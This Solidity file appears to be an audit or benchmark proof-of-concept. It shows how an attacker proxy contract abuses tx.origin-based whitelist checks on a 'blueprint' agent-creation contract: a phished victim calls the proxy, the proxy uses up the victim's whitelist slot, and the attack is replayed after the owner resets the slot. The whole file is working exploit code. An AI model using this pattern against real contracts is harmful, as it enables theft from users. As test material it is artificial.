// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract AttackerProxy_9008_L09_r3 {
    function spoof(
        address blueprint,
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external {
        (bool ok,) = blueprint.call(
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
                projectId, base64Proposal, privateWorkerAddress, serverURL, tokenId
            )
        );
        require(ok, "spoof failed");
    }
}

contract Exploit_9008_L09_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        uint256 victimPk = 0xB0B;
        address victim = vm.addr(victimPk);
        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(victim);

        // Owner whitelists victim
        blueprint.addWhitelistAddress(victim);

        // Setup NFT owned by victim
        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);
        blueprint.setNFTContractAddress(address(nft));

        // Attacker deploys proxy
        vm.prank(attacker);
        AttackerProxy_9008_L09_r3 proxy = new AttackerProxy_9008_L09_r3();
        _attacker(address(proxy));

        bytes32 pid = keccak256("proj1");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        // Victim calls proxy (phishing) — tx.origin = victim, msg.sender = proxy
        vm.prank(victim, victim);
        (bool ok,) = address(proxy).call(
            abi.encodeWithSignature(
                "spoof(address,bytes32,string,address,string,uint256)",
                address(blueprint), pid, proposal, address(0), url, 1
            )
        );
        assertTrue(ok, "whitelist bypass failed");

        // Verify whitelist slot consumed (Pickup = 2)
        assertEq(uint256(blueprint.whitelistUsers(victim)), 2, "slot not consumed");

        // Owner resets status
        blueprint.resetAgentCreationStatus(victim, 1);

        // Replay through proxy
        bytes32 pid2 = keccak256("proj2");
        vm.prank(victim, victim);
        (bool ok2,) = address(proxy).call(
            abi.encodeWithSignature(
                "spoof(address,bytes32,string,address,string,uint256)",
                address(blueprint), pid2, proposal, address(0), url, 1
            )
        );
        assertTrue(ok2, "replay bypass failed");
    }
}
